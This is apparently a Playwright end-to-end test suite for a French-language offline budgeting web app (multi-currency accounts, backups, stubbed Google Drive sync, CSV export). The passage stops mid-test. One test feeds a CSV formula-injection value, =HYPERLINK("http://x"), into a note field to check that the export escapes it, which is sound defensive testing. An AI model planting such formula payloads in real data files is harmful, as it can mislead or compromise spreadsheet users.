const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const { chromium } = require('playwright')
const { autonav } = require('./autonav.js');;

const ROOT = path.join(__dirname, '..');
const TYPES = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.json': 'application/json', '.webmanifest': 'application/manifest+json', '.svg': 'image/svg+xml', '.png': 'image/png' };
const today = new Intl.DateTimeFormat('en-CA', { timeZone: 'Africa/Kinshasa' }).format(new Date());   // jour LOCAL du contexte de test (Kinshasa), pas le jour UTC
const flat = s => s.replace(/\s/g, '');   // retire les espaces insécables de l'affichage des montants

let server, base, browser;

test.before(async () => {
  server = http.createServer((req, res) => {
    const f = path.join(ROOT, req.url.split('?')[0] === '/' ? 'index.html' : decodeURIComponent(req.url.split('?')[0]));
    if (!f.startsWith(ROOT) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { res.writeHead(404).end(); return; }
    res.writeHead(200, { 'content-type': TYPES[path.extname(f)] || 'application/octet-stream' }).end(fs.readFileSync(f));
  });
  await new Promise(r => server.listen(0, '127.0.0.1', r));
  base = `http://127.0.0.1:${server.address().port}/`;
  browser = await chromium.launch();
  const nc = browser.newContext.bind(browser);   // français et Kinshasa par défaut, comme un utilisateur type
  browser.newContext = (o = {}) => nc({ locale: 'fr-FR', timezoneId: 'Africa/Kinshasa', ...o });
});
test.after(async () => { await browser.close(); server.close(); });

async function skipOnboarding(p) {
  if (!(await p.locator('#onb').isVisible())) return;
  await p.fill('#oname', 'Test'); await p.fill('#obirth', '1990-01-01'); await p.click('#onbF1 button.primary'); await p.click('#onbSkip'); await idle(p);
}
async function open(ctx, init, opts = {}) {
  const page = autonav(await ctx.newPage());
  const errors = [];
  page.on('pageerror', e => errors.push(e.message));
  await page.route(/fonts\.(googleapis|gstatic)\.com|open\.er-api\.com|currency-api\.pages\.dev|cdn\.jsdelivr\.net/, r => r.abort());
  if (init) await page.addInitScript(init);
  await page.goto(base);
  await page.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  page.errors = errors;
  if (!opts.onboarding) await skipOnboarding(page);
  return page;
}
const idle = p => p.evaluate(() => window.gnsIdle());
async function addAccount(p, { kind, prov, name, bal, cur }) {
  await p.selectOption('#acur', cur); await p.selectOption('#akind', kind); await p.selectOption('#aprov', prov);
  await p.fill('#aname', name); await p.fill('#abal', String(bal)); await p.click('#af button');
  await idle(p);
}
async function addTx(p, { type, acc, amount, to }) {
  await p.click({ exp: '#tExp', inc: '#tInc', trf: '#tTrf' }[type]);
  await p.selectOption('#acc', { label: acc }); if (to) await p.selectOption('#to', { label: to });
  await p.fill('#amount', String(amount)); await p.click('#f button.primary');
  await idle(p);
}
async function setRate(p, cur, v) { await p.fill('#rate-' + cur, String(v)); await p.locator('#rate-' + cur).blur(); await idle(p); }
async function scenario(p) {
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await addAccount(p, { kind: 'mobile', prov: 'M-Pesa', name: 'M-Pesa CDF', bal: 280000, cur: 'CDF' });
  await setRate(p, 'CDF', 2800);
  await addTx(p, { type: 'exp', acc: 'M-Pesa CDF', amount: 5600 });
  await addTx(p, { type: 'trf', acc: 'Rawbank USD', to: 'M-Pesa CDF', amount: 100 });
}
async function expectScenario(p) {
  const accs = flat(await p.innerText('#accs')), tiles = flat(await p.innerText('#tiles'));
  assert.match(accs, /400,00\$US/);
  assert.match(accs, /554400CDF/);
  assert.match(tiles, /Totaldemescomptes598,00\$US/);
  assert.match(tiles, /Dépenses2,00\$US/);
}

test('comptes en USD et CDF, dépense, virement entre devises', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await scenario(p);
  await expectScenario(p);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('les données survivent à un rechargement (IndexedDB)', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await scenario(p);
  await p.reload(); await p.waitForFunction(() => document.getElementById('accs').children.length === 2);
  await expectScenario(p);
  assert.match(await p.innerText('#local'), /enregistrées sur cet appareil/);
  await ctx.close();
});

test('migration unique depuis les données de la version précédente (localStorage)', async () => {
  const ctx = await browser.newContext();
  const seed = d => { if (!localStorage.getItem('bud-cfg')) {
    localStorage.setItem('bud-cfg', JSON.stringify({ cur: 'CDF', rate: 2800, budgets: {}, accounts: [{ id: 'a1', kind: 'Banque', provider: 'Rawbank', name: 'Rawbank', balance: 100000 }] }));
    localStorage.setItem('bud-tx', JSON.stringify([{ id: 't1', type: 'exp', amount: 5000, date: d, acc: 'a1', cat: 'Logement', note: '' }]));
  } };
  const p = await open(ctx, `(${seed})(${JSON.stringify(today)})`);
  assert.match(flat(await p.innerText('#accs')), /95000CDF/);
  // la devise du compte est figée : changer la devise d'affichage ne la modifie pas
  await p.selectOption('#cur', 'USD');
  assert.match(flat(await p.innerText('#accs')), /95000CDF/);
  assert.match(flat(await p.innerText('#tiles')), /Totaldemescomptes33,93\$US/);
  // une opération ajoutée après la migration ne doit pas être écrasée par les anciennes données au rechargement
  await addTx(p, { type: 'exp', acc: 'Rawbank', amount: 5000 });
  await p.reload(); await p.waitForFunction(() => document.getElementById('accs').children.length === 1);
  assert.match(flat(await p.innerText('#accs')), /90000CDF/);
  await ctx.close();
});

test('sauvegarde puis restauration dans un navigateur vierge', async () => {
  const ctx = await browser.newContext({ acceptDownloads: true }); const p = await open(ctx);
  await scenario(p);
  const [dl] = await Promise.all([p.waitForEvent('download'), p.click('#bak')]);
  const file = path.join(os.tmpdir(), 'gns-e2e-' + Date.now() + '.json');
  await dl.saveAs(file); await idle(p);
  await p.reload(); await p.waitForFunction(() => /Dernière sauvegarde/.test(document.getElementById('local').textContent));

  const ctx2 = await browser.newContext(); const q = await open(ctx2);
  assert.equal(await q.locator('#accs .acc').count(), 0);
  await q.setInputFiles('#rstf', file);
  await q.waitForFunction(() => /restaurée/.test(document.getElementById('bstatus').textContent));
  await expectScenario(q);
  await q.reload(); await q.waitForFunction(() => document.getElementById('accs').children.length === 2);
  await expectScenario(q);
  await ctx.close(); await ctx2.close(); fs.unlinkSync(file);
});

test('restauration d\'une ancienne sauvegarde (format v1, comptes sans devise)', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  const file = path.join(os.tmpdir(), 'gns-e2e-old-' + Date.now() + '.json');
  fs.writeFileSync(file, JSON.stringify({ v: 1, exported: '2026-12-24', cfg: { cur: 'USD', rate: 2800, budgets: {}, accounts: [{ id: 'a', kind: 'Banque', provider: 'Rawbank', name: 'Rawbank', balance: 250 }] }, tx: [] }));
  await p.setInputFiles('#rstf', file);
  await p.waitForFunction(() => /restaurée/.test(document.getElementById('bstatus').textContent));
  assert.match(flat(await p.innerText('#accs')), /250,00\$US/);
  await ctx.close(); fs.unlinkSync(file);
});

test('un fichier invalide est refusé sans toucher aux données', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await scenario(p);
  const file = path.join(os.tmpdir(), 'gns-e2e-bad-' + Date.now() + '.json');
  fs.writeFileSync(file, '{"pas":"une sauvegarde"}');
  await p.setInputFiles('#rstf', file);
  await p.waitForFunction(() => /invalide/.test(document.getElementById('bstatus').textContent));
  await expectScenario(p);
  await ctx.close(); fs.unlinkSync(file);
});

test('l\'application s\'ouvre hors ligne', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await scenario(p);
  await p.evaluate(() => navigator.serviceWorker.ready);
  await p.reload(); await p.waitForFunction(() => navigator.serviceWorker.controller);
  await ctx.setOffline(true);
  await p.reload(); await p.waitForFunction(() => document.getElementById('accs').children.length === 2);
  await expectScenario(p);
  await ctx.close();
});

/* ---------- Sauvegarde Google Drive (Google et l'API Drive sont simulés) ---------- */

const GSI_STUB = `window.google={accounts:{oauth2:{
  initTokenClient:o=>({requestAccessToken:()=>setTimeout(()=>o.callback({access_token:'tok-1',expires_in:3600}),10)}),
  revoke:(t,cb)=>{window.__revoked=t;if(cb)cb()}}}};`;

function fakeDrive(initial) {
  const d = { text: initial || null, writes: 0 };
  d.handle = async route => {
    const req = route.request(), url = req.url(), m = req.method();
    const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': 'authorization,content-type', 'access-control-allow-methods': 'GET,POST,PATCH,OPTIONS' };
    const reply = (status, body) => route.fulfill({ status, headers: { ...cors, 'content-type': 'application/json' }, body: typeof body === 'string' ? body : JSON.stringify(body) });
    if (m === 'OPTIONS') return route.fulfill({ status: 204, headers: cors });
    if (req.headers().authorization !== 'Bearer tok-1') return reply(401, {});
    if (url.includes('uploadType=multipart')) { d.text = req.postData().split('\r\n\r\n')[2].split('\r\n--')[0]; d.writes++; return reply(200, { id: 'f1' }); }
    if (url.includes('uploadType=media')) { d.text = req.postData(); d.writes++; return reply(200, { id: 'f1' }); }
    if (url.includes('alt=media')) return reply(200, d.text);
    return reply(200, { files: d.text ? [{ id: 'f1', modifiedTime: '2026-12-24T10:00:00Z' }] : [] });
  };
  return d;
}

async function openWithDrive(drive, config = "window.GNS_CONFIG={googleClientId:'test-client',autoDelayMs:200};") {
  const ctx = await browser.newContext();
  await ctx.route('**/config.js', r => r.fulfill({ contentType: 'text/javascript', body: config }));
  await ctx.route('https://accounts.google.com/gsi/client', r => r.fulfill({ contentType: 'text/javascript', body: GSI_STUB }));
  await ctx.route('https://www.googleapis.com/**', drive.handle);
  const p = await open(ctx);
  return { ctx, p };
}
const bstatus = (p, re) => p.waitForFunction(r => new RegExp(r).test(document.getElementById('bstatus').textContent), re.source);

test('Drive : section masquée sans identifiant Google dans la configuration', async () => {
  const ctx = await browser.newContext();
  await ctx.route('**/config.js', r => r.fulfill({ contentType: 'text/javascript', body: "window.GNS_CONFIG={googleClientId:''};" }));
  const p = await open(ctx);
  await p.click('#tabs a[data-tab="settings"]');   // la sauvegarde est dans Réglages
  assert.equal(await p.isVisible('#drive'), false);
  await ctx.close();
});

test('Drive : la configuration publiée contient un identifiant client Google au bon format, sans secret', async () => {
  const src = require('fs').readFileSync(require('path').join(__dirname, '..', 'config.js'), 'utf8');
  const m = src.match(/googleClientId:\s*'([^']*)'/);
  assert.ok(m, 'googleClientId introuvable');
  assert.match(m[1], /^\d+-[a-z0-9]+\.apps\.googleusercontent\.com$/);
  assert.equal(/GOCSPX|client_secret/i.test(src), false);
});

test('Drive : sauvegarde puis restauration sur un autre appareil', async () => {
  const drive = fakeDrive();
  const a = await openWithDrive(drive);
  await a.p.click('#tabs a[data-tab="settings"]');
  await a.p.waitForSelector('#drive', { state: 'visible' });   // la section Drive apparaît quand l'identifiant client est configuré
  assert.equal(await a.p.isVisible('#drive'), true);
  await scenario(a.p);
  await a.p.click('#dsave'); await bstatus(a.p, /envoyée sur Google Drive/);
  assert.ok(drive.text.includes('Rawbank USD'));
  assert.match(await a.p.innerText('#dstate'), /Dernière sauvegarde Drive/);

  const b = await openWithDrive(drive);
  assert.equal(await b.p.locator('#accs .acc').count(), 0);
  await b.p.click('#drest'); await bstatus(b.p, /Drive restaurée/);
  await expectScenario(b.p);
  await a.ctx.close(); await b.ctx.close();
});

test('Drive : sauvegarde chiffrée, illisible sans la bonne phrase secrète', async () => {
  const drive = fakeDrive();
  const a = await openWithDrive(drive);
  await scenario(a.p);
  await a.p.fill('#pass', 'ma phrase'); await a.p.fill('#pass2', 'ma phrase');
  await a.p.click('#dsave'); await bstatus(a.p, /chiffrée/);
  assert.ok(!drive.text.includes('Rawbank'));
  assert.equal(JSON.parse(drive.text).enc, 1);

  const b = await openWithDrive(drive);
  await b.p.click('#drest'); await bstatus(b.p, /chiffrée : saisissez/);
  await b.p.fill('#pass', 'mauvaise'); await b.p.click('#drest'); await bstatus(b.p, /incorrecte/);
  assert.equal(await b.p.locator('#accs .acc').count(), 0);
  await b.p.fill('#pass', 'ma phrase'); await b.p.click('#drest'); await bstatus(b.p, /Drive restaurée/);
  await expectScenario(b.p);
  await a.ctx.close(); await b.ctx.close();
});

test('Drive : un état vide n\'écrase rien, une sauvegarde existante demande confirmation', async () => {
  const drive = fakeDrive('{"ancienne":"sauvegarde"}');
  const a = await openWithDrive(drive);
  await a.p.click('#dsave'); await bstatus(a.p, /Rien à sauvegarder/);
  assert.equal(drive.text, '{"ancienne":"sauvegarde"}');
  await addAccount(a.p, { kind: 'bank', prov: 'Rawbank', name: 'Neuf', bal: 1, cur: 'USD' });
  await a.p.click('#dsave'); await bstatus(a.p, /existe déjà/);
  assert.equal(drive.text, '{"ancienne":"sauvegarde"}');
  await a.p.click('#dsave'); await bstatus(a.p, /envoyée/);
  assert.ok(drive.text.includes('Neuf'));
  await a.ctx.close();
});

test('Drive : les modifications suivantes sont envoyées automatiquement', async () => {
  const drive = fakeDrive();
  const a = await openWithDrive(drive);
  await scenario(a.p);
  await a.p.click('#dsave'); await bstatus(a.p, /envoyée/);
  const before = drive.writes;
  await addTx(a.p, { type: 'exp', acc: 'Rawbank USD', amount: 7, });
  await a.p.waitForFunction(() => true);
  const deadline = Date.now() + 5000;
  // Une sauvegarde automatique encore en attente (déclenchée par le scénario) peut arriver avant celle de la dernière opération : on attend celle qui la contient.
  const nTx = () => { try { return JSON.parse(drive.text).tx.length; } catch (e) { return 0; } };
  while ((drive.writes === before || nTx() < 3) && Date.now() < deadline) await new Promise(r => setTimeout(r, 100));
  assert.ok(drive.writes > before, 'aucune sauvegarde automatique reçue');
  assert.equal(JSON.parse(drive.text).tx.length, 3);
  await a.ctx.close();
});

test('Drive : se déconnecter révoque le jeton et arrête les envois', async () => {
  const drive = fakeDrive();
  const a = await openWithDrive(drive);
  await scenario(a.p);
  await a.p.click('#dsave'); await bstatus(a.p, /envoyée/);
  await a.p.click('#dout');
  assert.equal(await a.p.evaluate(() => window.__revoked), 'tok-1');
  const w = drive.writes;
  await addTx(a.p, { type: 'exp', acc: 'Rawbank USD', amount: 1 });
  await new Promise(r => setTimeout(r, 800));
  assert.equal(drive.writes, w);
  await a.ctx.close();
});

test('restauration : annulation possible, même après rechargement', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await scenario(p);
  const other = path.join(os.tmpdir(), 'gns-e2e-other-' + Date.now() + '.json');
  fs.writeFileSync(other, JSON.stringify({ schema: 2, cfg: { cur: 'USD', rate: 2800, budgets: {}, accounts: [{ id: 'z', kind: 'Espèces', provider: 'Portefeuille', name: 'Autre', balance: 5, cur: 'USD' }] }, tx: [] }));
  await p.setInputFiles('#rstf', other); await bstatus(p, /restaurée/);
  assert.match(flat(await p.innerText('#accs')), /Autre/);
  await p.reload(); await p.waitForSelector('#undo:not([hidden])');
  await p.click('#undo'); await bstatus(p, /annulée/);
  await expectScenario(p);
  assert.equal(await p.isVisible('#undo'), false);
  await ctx.close(); fs.unlinkSync(other);
});

test('page de confidentialité disponible et liée depuis l\'application', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await p.click('footer a[href="confidentialite.html"]');
  await p.waitForURL(/confidentialite\.html$/);
  assert.match(await p.innerText('main'), /ne collecte aucune donnée personnelle/);
  assert.match(await p.innerText('main'), /Limited Use/);
  await ctx.close();
});

test('tableau de bord : répartition par catégorie, filtre interactif, par compte', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await addAccount(p, { kind: 'mobile', prov: 'M-Pesa', name: 'M-Pesa CDF', bal: 280000, cur: 'CDF' });
  await setRate(p, 'CDF', 2800);
  await p.click('#tExp');
  await p.selectOption('#acc', { label: 'Rawbank USD' }); await p.selectOption('#cat', 'food'); await p.fill('#amount', '30'); await p.click('#f button.primary'); await idle(p);
  await p.selectOption('#acc', { label: 'M-Pesa CDF' }); await p.selectOption('#cat', 'food'); await p.fill('#amount', '5600'); await p.click('#f button.primary'); await idle(p);   // 2 $
  await p.selectOption('#acc', { label: 'Rawbank USD' }); await p.selectOption('#cat', 'transport'); await p.fill('#amount', '8'); await p.click('#f button.primary'); await idle(p);
  const legend = flat(await p.innerText('#legend'));
  assert.match(legend, /Alimentation32,00\$US80%/);
  assert.match(legend, /Transport8,00\$US20%/);
  assert.match(flat(await p.innerText('#donutc')), /Totaldépensé40,00\$US/);
  // cliquer une catégorie : détail au centre + liste filtrée
  await p.click('#legend button:has-text("Transport")');
  assert.equal(await p.locator('#list li.tx').count(), 1);   // le clic ouvre la section Opérations, filtrée sur la catégorie
  assert.equal(await p.locator('#filt').isVisible(), true);
  await p.click('#tabs a[data-tab="home"]');
  assert.match(flat(await p.innerText('#donutc')), /Transport8,00\$US20%desdépenses/);
  await p.click('#tabs a[data-tab="ops"]');
  await p.click('#filtX');
  assert.equal(await p.locator('#list li.tx').count(), 3);
  // par compte
  await p.click('#bySeg button[data-by="acc"]');
  const byAcc = flat(await p.innerText('#legend'));
  assert.match(byAcc, /RawbankUSD38,00\$US/); assert.match(byAcc, /M-PesaCDF2,00\$US/);
  // période 12 mois, histogramme cliquable
  await p.click('#perSeg button[data-p="12"]');
  assert.equal(await p.locator('#hist g').count(), 12);
  assert.match(flat(await p.innerText('#top')), /Alimentation/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('export des dépenses : détail et résumé CSV, sans injection de formule', async () => {
  const ctx = await browser.newContext({ acceptDownloads: true }); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await p.click('#tExp'); await p.selectOption('#cat', 'food'); await p.fill('#amount', '12.5'); await p.fill('#note', '=HYPERLINK("http://x")'); await p.click('#f button.primary'); await idle(p);
  const [d1] = await Promise.all([p.waitForEvent('download'), p.click('#expDetail')]);
  assert.match(d1.suggestedFilename(), /^gns-budget-depenses-\d{4}-\d{2}\.csv$/);
  const f1 = path.join(os.tmpdir(), 'gns-exp-' + Date.now() + '.csv'); await d1.saveAs(f1);
  const csv = fs.readFileSync(f1, 'utf8');
  assert.match(csv, /^\ufeffdate,compte,devise,categorie,montant,montant_USD,note/);
  assert.match(csv, /Rawbank USD,USD,Alimentation,12.5,12.5,"'=HYPERLINK\(""http:\/\/x""\)"/);
  const [d2] = await Promise.all([p.waitForEvent('download'), p.click('#expSum')]);
  const f2 = path.join(os.tmpdir(), 'gns-sum-' + Date.now() + '.csv'); await d2.saveAs(f2);
  const sum = fs.readFileSync(f2, 'utf8');
  assert.match(sum, /Alimentation,12.5,100/); assert.match(sum, /TOTAL,12.5,100/);
  fs.unlinkSync(f1); fs.unlinkSync(f2);
  await ctx.close();
});

test('export : message clair quand il n\'y a aucune dépense', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await p.click('#expDetail');
  assert.match(await p.innerText('#expStatus'), /Aucune dépense à exporter/);
  await ctx.close();
});

test('langues : anglais depuis le navigateur, changement de langue mémorisé', async () => {
  const ctx = await browser.newContext({ locale: 'en-US' }); const p = await open(ctx);
  assert.match(await p.innerText('#dash h2'), /Dashboard/);
  assert.equal(await p.getAttribute('html', 'lang'), 'en');
  await p.selectOption('#lang', 'fr'); await idle(p);
  assert.match(await p.innerText('#dash h2'), /Tableau de bord/);
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  assert.match(await p.innerText('#dash h2'), /Tableau de bord/);
  await ctx.close();
});

test('pays : le catalogue propose les opérateurs et devises du pays (Cameroun, franc CFA)', async () => {
  const ctx = await browser.newContext({ timezoneId: 'Africa/Douala' }); const p = await open(ctx);
  assert.equal(await p.inputValue('#country'), 'CM');
  await p.selectOption('#akind', 'mobile');
  const ops = await p.locator('#aprov option').allTextContents();
  assert.ok(ops.includes('MTN MoMo') && ops.includes('Orange Money') && !ops.includes('M-Pesa'));
  const curs = await p.locator('#acur option').allTextContents();
  assert.equal(curs[0], 'XAF');
  await p.selectOption('#acur', 'XAF'); await p.selectOption('#aprov', 'MTN MoMo');
  await p.fill('#aname', 'MoMo'); await p.fill('#abal', '50000'); await p.click('#af button'); await idle(p);
  assert.match(flat(await p.innerText('#accs')), /50000FCFA/);
  // le franc CFA s'obtient depuis l'euro : un taux EUR suffit
  await setRate(p, 'EUR', 0.92);
  assert.equal(await p.locator('#rateWarn').isVisible(), false);
  assert.match(flat(await p.innerText('#tiles')), /Totaldemescomptes\d/);
  await ctx.close();
});

test('taux manquant : avertissement visible, aucun total inventé', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'R', bal: 500, cur: 'USD' });
  await addAccount(p, { kind: 'mobile', prov: 'M-Pesa', name: 'M', bal: 280000, cur: 'CDF' });
  assert.equal(await p.locator('#rateWarn').isVisible(), true);
  assert.match(flat(await p.innerText('#tiles')), /Totaldemescomptes—/);
  await setRate(p, 'CDF', 2800);
  assert.equal(await p.locator('#rateWarn').isVisible(), false);
  assert.match(flat(await p.innerText('#tiles')), /Totaldemescomptes600,00\$US/);
  await ctx.close();
});

test('première utilisation : nom, date de naissance, sources d\'argent cumulées', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx, null, { onboarding: true });
  assert.equal(await p.locator('#onb').isVisible(), true);
  assert.equal(await p.evaluate(() => document.querySelector('.wrap').inert), true);
  // validation : nom et date de naissance obligatoires
  await p.click('#onbF1 button.primary');
  assert.match(await p.innerText('#onbErr1'), /nom/);
  await p.fill('#oname', 'Marie Ngoy'); await p.fill('#obirth', '2999-01-01'); await p.click('#onbF1 button.primary');
  assert.match(await p.innerText('#onbErr1'), /date de naissance valide/);
  await p.fill('#obirth', '1990-05-17'); await p.click('#onbF1 button.primary');
  assert.equal(await p.locator('#onb2').isVisible(), true);
  assert.equal(await p.isDisabled('#onbDone'), true);
  // sources : banque (USD), mobile money (CDF), autre source (nom obligatoire)
  await p.selectOption('#ocur', 'USD'); await p.selectOption('#okind', 'bank'); await p.selectOption('#oprov', 'Rawbank'); await p.fill('#oamt', '500'); await p.click('#onbF2 button.primary');
  await p.selectOption('#ocur', 'CDF'); await p.selectOption('#okind', 'mobile'); await p.selectOption('#oprov', 'M-Pesa'); await p.fill('#oamt', '280000'); await p.click('#onbF2 button.primary');
  await p.selectOption('#okind', 'other'); await p.fill('#oamt', '28000'); await p.click('#onbF2 button.primary');
  assert.match(await p.innerText('#onbErr2'), /nom à cette source/);
  await p.fill('#osrcname', 'Loyers'); await p.click('#onbF2 button.primary');
  assert.equal(await p.locator('#osrc li').count(), 3);
  assert.match(flat(await p.innerText('#otot')), /500,00\$US\+308000CDF/);
  assert.equal(await p.isDisabled('#onbDone'), false);
  await p.click('#onbDone'); await idle(p);
  assert.equal(await p.locator('#onb').isVisible(), false);
  assert.match(await p.innerText('#hello'), /Bonjour, Marie Ngoy/);
  assert.equal(await p.locator('#accs .acc').count(), 3);
  assert.match(flat(await p.innerText('#accs')), /AUTRESOURCEDEREVENUS/);
  // cumul : 500 + 308 000 / 2 800 = 610 $
  await setRate(p, 'CDF', 2800);
  assert.match(flat(await p.innerText('#wTotal')), /610,00\$US/);
  assert.match(flat(await p.innerText('#wSplit')), /500,00\$US\+308000CDF/);
  const kinds = flat(await p.innerText('#wKinds'));
  assert.match(kinds, /Banque500,00\$US/); assert.match(kinds, /Mobilemoney100,00\$US/); assert.match(kinds, /Autresourcederevenus10,00\$US/);
  assert.match(flat(await p.innerText('#tiles')), /Totaldemescomptes610,00\$US/);
  // mémorisé : plus d'assistant au rechargement
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  assert.equal(await p.locator('#onb').isVisible(), false);
  assert.match(await p.innerText('#hello'), /Marie Ngoy/);
  assert.equal(await p.inputValue('#pbirth'), '1990-05-17');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('première utilisation : restaurer une sauvegarde depuis l\'assistant (nouvel appareil)', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx, null, { onboarding: true });
  const file = path.join(os.tmpdir(), 'gns-e2e-onb-' + Date.now() + '.json');
  fs.writeFileSync(file, JSON.stringify({ app: 'gns-budget', schema: 3, exported: '2026-12-24', cfg: { cur: 'USD', rates: {}, budgets: {}, country: '', lang: 'fr', profile: { name: 'Ana', birth: '1990-01-01' }, onboarded: true, customCats: [], accounts: [{ id: 'a', kind: 'bank', provider: 'Rawbank', name: 'Rawbank', balance: 10, cur: 'USD' }] }, tx: [] }));
  await p.setInputFiles('#rstf', file);
  await p.waitForFunction(() => document.getElementById('onb').hidden);
  assert.match(await p.innerText('#hello'), /Ana/);
  assert.match(flat(await p.innerText('#accs')), /10,00\$US/);
  await ctx.close(); fs.unlinkSync(file);
});

test('dépense absente de la liste : saisir son nom et son montant', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 100, cur: 'USD' });
  await p.click('#tExp');
  await p.selectOption('#cat', '__new');
  assert.equal(await p.locator('#newCatWrap').isVisible(), true);
  await p.fill('#amount', '15'); await p.click('#f button.primary');
  assert.match(await p.innerText('#status'), /nom de la dépense/);
  await p.fill('#newCat', '  Coiffure  '); await p.click('#f button.primary'); await idle(p);
  assert.match(await p.innerText('#list'), /Coiffure/);
  assert.match(flat(await p.innerText('#list')), /−15,00\$US/);
  assert.ok((await p.locator('#cat option').allTextContents()).includes('Coiffure'));
  assert.match(await p.innerText('#budgets'), /Coiffure/);
  assert.match(flat(await p.innerText('#legend')), /Coiffure15,00\$US100%/);
  // même nom, autre casse : réutilisé ; nom d'une catégorie prédéfinie : on la retrouve
  await p.selectOption('#cat', '__new'); await p.fill('#amount', '5'); await p.fill('#newCat', 'coiffure'); await p.click('#f button.primary'); await idle(p);
  await p.selectOption('#cat', '__new'); await p.fill('#amount', '7'); await p.fill('#newCat', 'alimentation'); await p.click('#f button.primary'); await idle(p);
  const opts = await p.locator('#cat option').allTextContents();
  assert.equal(opts.filter(o => /coiffure/i.test(o)).length, 1);
  assert.equal(opts.filter(o => /alimentation/i.test(o)).length, 1);
  assert.match(flat(await p.innerText('#legend')), /Coiffure20,00\$US74%/);
  assert.match(flat(await p.innerText('#legend')), /Alimentation7,00\$US26%/);
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  assert.ok((await p.locator('#cat option').allTextContents()).includes('Coiffure'));
  await ctx.close();
});

/* ---------- Phase 4 ---------- */
const isoOf = d => d.toISOString().slice(0, 10);
function monthsAgo(n, daysBack = 0) {   // même jour du mois, n mois plus tôt, après avoir reculé de daysBack jours
  const base = new Date(Date.now() - daysBack * 864e5), t = base.getUTCFullYear() * 12 + base.getUTCMonth() - n;
  const y = Math.floor(t / 12), m = t % 12, dim = new Date(Date.UTC(y, m + 1, 0)).getUTCDate();
  return isoOf(new Date(Date.UTC(y, m, Math.min(base.getUTCDate(), dim))));
}
const waitText = (p, sel, re) => p.waitForFunction(([s, r]) => new RegExp(r).test(document.querySelector(s).textContent), [sel, re.source]);

test('récurrence : les échéances passées sont ajoutées une seule fois, même après rechargement', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 1000, cur: 'USD' });
  await p.selectOption('#rtype', 'exp'); await p.selectOption('#rcat', 'housing');
  await p.fill('#ramt', '10'); await p.fill('#rstart', monthsAgo(2, 10)); await p.fill('#rnote', 'Loyer');
  await p.click('#recF button.primary'); await idle(p);
  assert.match(await p.innerText('#recStatus'), /3 opération/);
  assert.match(await p.innerText('#recList'), /Loyer/);
  await p.click('#perSeg button[data-p="12"]');
  assert.match(flat(await p.innerText('#legend')), /Logement30,00\$US/);
  assert.match(flat(await p.innerText('#accs')), /970,00\$US/);
  assert.match(await p.innerText('#list'), /↻/);
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  await p.click('#perSeg button[data-p="12"]');
  assert.match(flat(await p.innerText('#legend')), /Logement30,00\$US/);   // pas de doublon
  assert.match(await p.innerText('#upList'), /Loyer/);                     // prochaine échéance annoncée
  await p.click('#recList button'); await idle(p);
  assert.match(await p.innerText('#recList'), /Aucune opération récurrente/);
  assert.match(flat(await p.innerText('#legend')), /Logement30,00\$US/);   // les opérations déjà ajoutées restent
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('alertes : budget presque atteint, dépassé, solde bas', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 200, cur: 'USD' });
  await p.fill('#b-food', '100'); await p.locator('#b-food').blur(); await idle(p);
  await p.click('#tExp'); await p.selectOption('#cat', 'food'); await p.fill('#amount', '85'); await p.click('#f button.primary'); await idle(p);
  assert.match(await p.innerText('#alerts'), /presque atteint : 85 %/);
  await p.selectOption('#cat', 'food'); await p.fill('#amount', '30'); await p.click('#f button.primary'); await idle(p);
  assert.match(await p.innerText('#alerts'), /Budget Alimentation dépassé/);
  await p.fill('#ab-' + (await p.locator('#accs input[id^="ab-"]').first().getAttribute('id')).slice(3), '100'); await p.locator('#accs input[id^="ab-"]').first().blur(); await idle(p);
  assert.match(await p.innerText('#alerts'), /Solde bas : Rawbank USD/);
  assert.equal(await p.locator('#alerts .alert').count(), 2);
  await ctx.close();
});

test('SMS mobile money : préremplit le formulaire sans rien enregistrer', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 100, cur: 'USD' });
  await addAccount(p, { kind: 'mobile', prov: 'M-Pesa', name: 'M-Pesa CDF', bal: 50000, cur: 'CDF' });
  await p.click('#smsBox summary');
